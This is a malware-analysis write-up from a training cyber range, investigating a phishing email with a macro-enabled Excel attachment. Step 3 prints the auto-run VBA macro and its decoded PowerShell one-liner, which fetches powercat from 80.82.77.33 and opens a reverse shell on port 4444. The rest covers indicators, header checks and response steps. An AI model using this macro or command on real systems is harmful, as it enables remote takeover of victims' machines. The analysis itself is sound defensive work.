# Case 04: Macro Phishing (Malicious Excel Macro → Reverse Shell)

| Field | Detail |
|---|---|
| **Case type** | Phishing investigation: malicious macro-enabled Office attachment |
| **Severity** | High |
| **Verdict** | ✅ True Positive: Phishing delivering a macro downloader / reverse shell |
| **Environment** | CyberWarFare Labs CCDA cyber range (TheHive 5 incident management) |
| **Tools** | TheHive, Kali Linux (`python3`, `sha256sum`, `sed`, `olevba`), VirusTotal, MXToolbox |
| **Analyst** | Malaka ([@malaka-cyber99](https://github.com/malaka-cyber99)) |
| **Date of analysis** | 28 December 2026 |

---

## 1. Scenario

TheHive case **"Macro Phishing Investigation"** contained a reported email with an Excel attachment.

**Goal:** determine what the attachment does **without opening it**, extract the indicators, and assess the impact.

> 🔒 **Handling:** I treated the attachment as live malware. All work was done statically in a Kali VM, inside a separate folder (`~/lab04`). The workbook was never opened in Excel or LibreOffice.

---

## 2. Investigation Steps

### Step 1: Review the email
```bash
mkdir -p ~/lab04 && cp ~/Downloads/Project*.eml ~/lab04/case03.eml
cd ~/lab04
sed '/^\s*$/q' case03.eml      # headers only; \s* also handles CRLF line endings
```

![Email headers](images/04-email-headers.png)

| Field | Value | Observation |
|---|---|---|
| From / Return-Path | `support@confidential[.]xyz` | Generic "support" sender on a `.xyz` domain |
| To / Delivered-To | `bt-emp01@localhost` | Targeted employee: **Emp01** |
| Subject | *Project sreamlining \| Confidential Document* | Misspelling ("sreamlining") plus a "confidential" lure |
| X-Mailer | `sendEmail-1.56` | Command-line mailer, the same tool seen in [Case 03](03-suspicious-attachment-phishing.md) |
| Received | `localhost [127.0.0.1]` only | Injected locally in the lab, so no external source IP |

**Social engineering:** the body stresses that the file *"contains vital macros crucial for our ongoing project"*. This primes the victim to click **"Enable Content"**, which is exactly what the attack needs.

**Attachment:** `Content-Type: application/vnd.ms-excel; name="Confidential.xlsm"`. The **`.xlsm`** extension means a **macro-enabled** workbook. The base64 starts with `UEsDB` (`PK`), the ZIP signature, because modern Office files are ZIP containers.

### Step 2: Extract the attachment and hash it
```bash
python3 -I -c "import email; m=email.message_from_binary_file(open('case03.eml','rb')); [open(p.get_filename(),'wb').write(p.get_payload(decode=True)) for p in m.walk() if p.get_filename()]"
file Confidential.xlsm
sha256sum Confidential.xlsm
```

| Check | Result |
|---|---|
| File type | Microsoft Excel 2007+ (OOXML, macro-enabled) |
| SHA256 | `734bc76241a5f4675e38f9090c0dcac9fb25d64eeb86a635d2917fade8b8f4f0` |
| Notable container entry | `xl/vbaProject.bin`, where the VBA macro project is stored |

![Extraction and hash](images/04-extract-hash.png)

### Step 3: Extract and analyse the macro with `olevba`
```bash
olevba Confidential.xlsm
```

**Macro code (`Module1.bas`):**
```vba
Sub xDa()
  Dim ets
  ets = "cG93ZXJzaGVsbCAtYyAiSUVYKE5ldy1PYmplY3QgU3lzdGVtLk5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vODAuODIuNzcuMzMvcG93ZXJjYXQucHMxJyk7cG93ZXJjYXQgLWMgODAuODIuNzcuMzMgLXAgNDQ0NCAtZSBjbWQi"
  Call Shell(ets, vbHide)
End Sub
Sub AutoOpen()
  xDa
End Sub
Sub Workbook_Open()
  xDa
End Sub
```

**Decoded base64 payload:**
```powershell
powershell -c "IEX(New-Object System.Net.WebClient).DownloadString('http://80.82.77.33/powercat.ps1');powercat -c 80.82.77.33 -p 4444 -e cmd"
```

| Element | Meaning |
|---|---|
| `AutoOpen` / `Workbook_Open` | **Auto-execute** as soon as the workbook opens and macros are enabled |
| `Shell(..., vbHide)` | Runs an OS command in a **hidden** window |
| Base64 string | **Obfuscation** to hide the command from casual inspection and simple filters |
| `DownloadString(...)` + `IEX` | Downloads `powercat.ps1` and runs it **in memory** (fileless) |
| `powercat -c 80.82.77.33 -p 4444 -e cmd` | Opens a **reverse shell**, handing `cmd.exe` to the attacker on port **4444** |

`olevba` flagged: 2× **AutoExec**, plus suspicious `Shell`, `vbHide`, `powershell`, `Net.WebClient`, `DownloadString` and Base64 strings. It also extracted IOCs: `80.82.77.33` and `http://80.82.77.33/powercat.ps1`.

![olevba output](images/04-olevba.png)

> 📝 **Analyst note:** as written, the macro passes the **still-encoded** base64 string straight to `Shell`, so on a real host the command would likely fail to run. The **intent** (hidden PowerShell download plus reverse shell) is unambiguous, so the verdict stays **malicious**.

### Step 4: Check the attachment's reputation (hash lookup)
| Source | Result |
|---|---|
| **VirusTotal** | **23/67** malicious; community score −7; tags `macro-run-file`, `auto-open`, `macros`, `calls-wmi`, `run-file`; threat categories **trojan / downloader**. VirusTotal Code Insights independently describes the same powercat download and port 4444 shell |

![VirusTotal file report](images/04-vt-file.png)

### Step 5: Check the C2 IP's reputation
| Source | Result |
|---|---|
| **VirusTotal** | **12/92** malicious; community score **−77**; NL, **AS202425 (IP Volume inc)**. Guardpot reports 1,347 malicious events across 18 attack types (scanning, brute force, spam relay, remote command execution) |

> 🔗 **Pattern:** the embedded IP in [Case 03](03-suspicious-attachment-phishing.md) (`94.102.49.193`) sits in the **same autonomous system, AS202425**. Both lures were also sent with `sendEmail-1.56`.

![VirusTotal IP report](images/04-vt-ip.png)

### Step 6: Check sender authentication
| Check | Result |
|---|---|
| DMARC Compliant | ❌ **No DMARC record found** |
| SPF Alignment | ✅ Pass (`Return-Path` and `From` are both `confidential.xyz`) |
| SPF Authenticated | ❌ Fail |
| DKIM Alignment / Authenticated | ❌ / ❌ |

**Alignment ≠ authentication.** The domains match, but the sending server isn't authorised and nothing is signed, so the message is unauthenticated.

![MXToolbox header analysis](images/04-mxtoolbox.png)

---

## 3. Findings

| Field | Value |
|---|---|
| **Sender** | `support@confidential[.]xyz` |
| **Receiver** | `bt-emp01@localhost` |
| **Attachment** | `Confidential.xlsm` |
| **Attachment type** | **XLS + Macros** |
| **Attachment SHA256** | `734bc76241a5f4675e38f9090c0dcac9fb25d64eeb86a635d2917fade8b8f4f0` |
| **Attachment reputation** | **Malicious** (VT 23/67) |
| **List of URLs** | `hxxp://80[.]82[.]77[.]33/powercat.ps1` |
| **List of IPs** | `80[.]82[.]77[.]33` (payload host and reverse-shell C2, TCP 4444) |
| **URL / IP reputation** | **Malicious** (VT 12/92) |
| **Mail header analysis** | SPF ❌ (aligned, not authenticated), DKIM ❌, DMARC ❌ (no record) |
| **Mail categorization** | **Phishing** |

### Indicators of Compromise (defanged)
| Type | Indicator | Action |
|---|---|---|
| File (SHA256) | `734bc76241a5f4675e38f9090c0dcac9fb25d64eeb86a635d2917fade8b8f4f0` | Block on gateway / EDR; hunt across endpoints |
| IP | `80[.]82[.]77[.]33` | Block inbound/outbound at firewall |
| URL | `hxxp://80[.]82[.]77[.]33/powercat.ps1` | Block at web proxy |
| Network | Outbound TCP **4444** to `80[.]82[.]77[.]33` | Alert / block |
| Sender | `support@confidential[.]xyz` | Block at email gateway |
| Process | `EXCEL.EXE` spawning `powershell.exe` | EDR detection rule |

### MITRE ATT&CK Mapping
| Technique | ID |
|---|---|
| Phishing: Spearphishing Attachment | T1566.001 |
| User Execution: Malicious File | T1204.002 |
| Command and Scripting Interpreter: Visual Basic | T1059.005 |
| Command and Scripting Interpreter: PowerShell | T1059.001 |
| Obfuscated Files or Information (Base64) | T1027 |
| Ingress Tool Transfer (`powercat.ps1`) | T1105 |
| Non-Application Layer Protocol (raw TCP reverse shell) | T1095 |

---

## 4. Verdict

**True Positive: Phishing with a malicious macro.** A "confidential project" lure delivers a macro-enabled workbook whose auto-run VBA launches hidden PowerShell to fetch **powercat** and open a **reverse shell** to `80.82.77.33:4444`. The attachment and the C2 IP are both confirmed malicious by independent sources.

## 5. Recommended Response

1. **Contain:** block the hash, IP, URL, sender and outbound TCP 4444 to the C2.
2. **Scope:** search mail logs for the subject, sender or hash, and purge all copies.
3. **Hunt:** look in EDR/Sysmon for `EXCEL.EXE → powershell.exe` process chains, and in firewall/proxy logs for any connection to `80.82.77.33`.
4. **If executed:** isolate the host immediately, collect memory and disk evidence, reset the user's credentials, and investigate lateral movement from that host.
5. **Harden:** block macros in files from the internet (Microsoft's Mark-of-the-Web default), enable ASR rules that stop Office apps creating child processes, and enforce DMARC at the gateway.

## 6. Lessons Learned

- **`.xlsm` / `.docm` from outside the company is a red flag**, especially when the email *asks* you to enable macros.
- **`olevba` turns an unknown Office file into readable code** in seconds, and even decodes Base64 for you.
- **Read what the code would actually do**, not just the keywords. Here the payload is malicious in intent even if it might not run as written.
- **Correlate across cases.** Shared infrastructure (AS202425) and the same mailer (`sendEmail`) link Cases 03 and 04.
- **SPF alignment can pass while authentication fails.** DMARC needs both.

---

*This case was completed in a training cyber range. All indicators come from the lab scenario and are shared for educational purposes.*
